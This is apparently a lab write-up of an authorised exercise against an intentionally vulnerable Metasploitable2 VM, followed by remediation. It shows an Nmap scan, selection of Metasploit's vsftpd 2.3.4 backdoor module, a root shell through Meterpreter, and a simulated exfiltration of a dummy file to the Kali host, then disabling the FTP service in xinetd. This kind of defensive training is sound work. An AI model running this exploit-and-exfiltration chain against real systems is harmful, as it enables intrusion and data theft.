# Attack and Remediation Walkthrough

## Scope and safety

This project records a red-to-blue exercise against an intentionally vulnerable Metasploitable2 virtual machine. Kali Linux was used as the attacker and testing machine. The work was limited to the lab target and a harmless dummy file.

The recorded setup used VirtualBox **NAT**. That is not equivalent to a fully isolated lab and may allow outbound connectivity. Before repeating this exercise, use a VirtualBox **Internal Network**, disable other network adapters, and take recovery snapshots. Perform the exercise only on systems you own or have explicit permission to test. The screenshots do not establish that an isolated network or snapshots were used in this run.

### Lab details

- **Attacker:** Kali Linux; the recorded listener address was `10.0.2.6`.
- **Victim:** Metasploitable2; the captured target address was `10.0.2.9`.
- **Platform:** VirtualBox.
- **Tools observed:** Nmap, Metasploit Framework/Meterpreter, Linux shell tools, `netstat`, nano, and xinetd.
- **Test data:** `/tmp/exfil_test.txt`, containing a harmless line of simulated lab data.

These IPs are examples from the captured run, not addresses to scan outside the authorized lab.

## 1. Identify the victim and enumerate services

The victim's `ifconfig` output identified its lab interface and address. From Kali, the following scan used default Nmap scripts and service/version detection:

```bash
nmap -sVC -T4 10.0.2.9
```

The visible results included **21/tcp open, FTP, vsftpd 2.3.4**. Nmap also reported anonymous FTP login and unencrypted FTP control/data connections. Other services were exposed, including SSH and Telnet; this exercise focused on the FTP path rather than attempting to remediate the whole host. The screenshots show only portions of the complete scan output.

![Victim interface showing 10.0.2.9](../assets/screenshots/01-image1.png)

*Evidence 01 — Metasploitable2 interface and target address.*

![Initial Nmap scan showing FTP, SSH, Telnet and other services](../assets/screenshots/02-image2.png)

*Evidence 02 — Initial service/version scan; port 21 is identified as vsftpd 2.3.4.*

![Continuation of the initial Nmap scan showing further service and host information](../assets/screenshots/03-image3.png)

*Evidence 03 — Additional visible scan output and host information.*

![Close-up of FTP service and anonymous login findings](../assets/screenshots/04-image4.png)

*Evidence 04 — Close-up of the same FTP finding, not an independent second scan.*

## 2. Select the backdoor module and obtain access

Metasploit was started with `msfconsole`. Searching for `vsftpd` returned a denial-of-service module and the **vsftpd 2.3.4 Backdoor Command Execution** module. The backdoor module was selected:

```text
search vsftpd
use exploit/unix/ftp/vsftpd_234_backdoor
```

The operator reported setting `RHOSTS` to the target address. The screenshot shows `LHOST` set to the Kali address and the exploit being run; the RHOSTS-setting command itself is not visible. Metasploit reported a backdoor spawn and an opened Meterpreter session. The preliminary automated check's wording was only that the target *appeared* vulnerable; the subsequent session message is the evidence of access in this run.

![Starting Metasploit Framework](../assets/screenshots/05-image5.png)

*Evidence 05 — Metasploit console started.*

![Metasploit search results for vsftpd modules](../assets/screenshots/06-image6.png)

*Evidence 06 — Search results include the 2.3.4 backdoor module.*

![Selecting the vsftpd backdoor module](../assets/screenshots/07-image7.png)

*Evidence 07 — Backdoor module selected.*

![Exploit output reporting a spawned backdoor and an opened Meterpreter session](../assets/screenshots/08-image8.png)

*Evidence 08 — Metasploit reports a Meterpreter session from the target to the Kali listener.*

## 3. Inspect privileges

From Meterpreter, the `shell` command opened a command shell. The screenshot shows `pwd` returning `/root` and `sudo -l` reporting that user `root` could run commands as all users. This supports a **root-identified shell context**. No `id` or `whoami` output is shown, and the evidence does not show a separate privilege-escalation action.

![Shell output showing /root and sudo privileges for root](../assets/screenshots/09-image9.png)

*Evidence 09 — Shell and privilege inspection.*

## 4. Simulate data exfiltration

A harmless file was created and read in the shell:

```bash
echo "simulated lab data for exfiltration test" > /tmp/exfil_test.txt
cat /tmp/exfil_test.txt
```

In Meterpreter, the victim's `/tmp` listing showed a 41-byte `exfil_test.txt`. The captured download command used a double leading slash on the source path:

```text
download //tmp/exfil_test.txt /home/kali/exfil_test.txt
```

Meterpreter reported the download complete, and a subsequent Kali directory listing showed a 41-byte file at the destination. The evidence does not show a local content read or a checksum comparison, so byte-for-byte integrity was not independently verified. The filename and contents were test data, not actual sensitive data.

![Creating and displaying the harmless test file](../assets/screenshots/10-image10.png)

*Evidence 10 — Dummy file creation and content.*

![Meterpreter listing of the victim file and completed download](../assets/screenshots/11-image11.png)

*Evidence 11 — Remote file listing and reported transfer completion.*

![Kali home directory listing showing the downloaded file](../assets/screenshots/12-image12.png)

*Evidence 12 — A 41-byte destination file appears in Kali's home directory.*

## 5. Switch to the defender: remove the victim copy

On the Metasploitable2 console, the victim's `/tmp` directory contained `exfil_test.txt`. The file was removed and the directory was listed again:

```bash
sudo rm -f /tmp/exfil_test.txt
ls -la /tmp/
```

The second listing no longer displayed the file. This confirms removal from the shown victim directory, **not** removal of the copy on Kali or any other possible copies. The modification times shown in the two victim-file screenshots differ; the reason is not established by the evidence.

![Victim /tmp directory listing with the dummy file](../assets/screenshots/13-image13.png)

*Evidence 13 — Victim-side file before deletion.*

![Removal of the dummy file and victim directory listing afterward](../assets/screenshots/14-image14.png)

*Evidence 14 — Victim-side deletion and subsequent listing.*

## 6. Investigate the FTP listener

A local listener check showed `xinetd` listening on TCP port 21. The same filtered output did not show a port 6200 listener at that moment:

```bash
sudo netstat -tulnp | grep -E ':(21|6200)([[:space:]]|$)'
```

A search of the xinetd configuration found `/etc/xinetd.d/vsftpd`, including `server = /usr/sbin/vsftpd`:

```bash
grep -Rin vsftpd /etc/xinetd.conf /etc/xinetd.d 2>/dev/null
```

This explained why looking for a standalone `/etc/init.d/vsftpd` service was not the right way to manage the FTP listener in this setup. A package-manager query in the lab reported vsftpd as not installed as a Debian package; this does not contradict a program being present or launched outside that package record. The evidence does not establish exactly how the binary was installed.

![Filtered listener output showing xinetd on port 21](../assets/screenshots/15-image15.png)

*Evidence 15 — Before the change, xinetd is listening on port 21; no port 6200 listener appears in this output.*

![Search results locating the xinetd vsftpd configuration](../assets/screenshots/16-image16.png)

*Evidence 16 — The service definition identifies `/usr/sbin/vsftpd`.*

## 7. Disable the vulnerable FTP entry

The service definition in `/etc/xinetd.d/vsftpd` was edited to contain:

```text
disable = yes
```

The source document lists a command to back up the configuration before editing, but the screenshots do not independently show that the backup command was executed. The screenshots do show nano saving the file and the following reload completing successfully:

```bash
sudo /etc/init.d/xinetd reload
```

A subsequent local `netstat` check for ports 21 and 6200 returned no matching output. This is evidence that neither listener appeared in that local check at that moment. It is **not** proof that all attacker sessions were terminated or that the machine was fully cleaned.

![Nano showing disable equals yes in the xinetd FTP service definition](../assets/screenshots/17-image17.png)

*Evidence 17 — The editor buffer shows the FTP service disabled.*

![Saved configuration, successful xinetd reload and no matching listener output](../assets/screenshots/18-image18.png)

*Evidence 18 — The configuration was saved, xinetd reloaded, and the filtered listener check returned no lines.*

## 8. Re-test from Kali

The Kali scan was repeated:

```bash
nmap -sVC -T4 10.0.2.9
```

In the visible post-change results, the open-port list begins with **22/tcp SSH**; FTP on port 21 is not listed as open. This is consistent with the FTP path being closed or otherwise not open in the scan. The screenshot does not show an explicit `21/tcp closed` line, the end of the scan, or a specific external port 6200 result.

**Correction:** The source document describes closing “vsftp in port 22.” FTP was on **port 21**. Port **22** was SSH and remained visibly open. Disabling the xinetd FTP entry does not patch or uninstall the vulnerable software and does not secure the other services on the target.

![Post-change scan showing SSH open on 22 and no FTP on 21 in the visible results](../assets/screenshots/19-image19.png)

*Evidence 19 — Post-change Nmap output supports that FTP is no longer listed as open.*

## Further validation and lessons learned

- Place both VMs on an Internal Network, disable other adapters, and confirm connectivity within the lab before running future scans.
- A targeted Nmap scan for ports 21 and 6200 from Kali would make their external state explicit; the screenshots supplied here do not show that exact re-test.
- Confirm existing sessions and investigate logs as separate defensive tasks. Removing a file or disabling a listener does not, on its own, prove a compromised host is clean.
- For real systems, follow incident-response procedures and use a supported, trusted rebuild or properly patched deployment as appropriate. This intentionally vulnerable VM is not a production-hardening guide.
- Record `id`, file hashes, scan output, and timestamps in future runs to strengthen the evidence trail.

## Evidence and screenshot privacy

All 19 screenshots were reviewed and are included in their original document order above; the close-up in evidence 04 repeats part of evidence 02. The images expose private lab IP and MAC addresses, hostnames, account names, paths, service details, SSH fingerprints and filenames. Review them before publishing a public repository and redact anything you do not want public. No plaintext password is visible in the reviewed images.
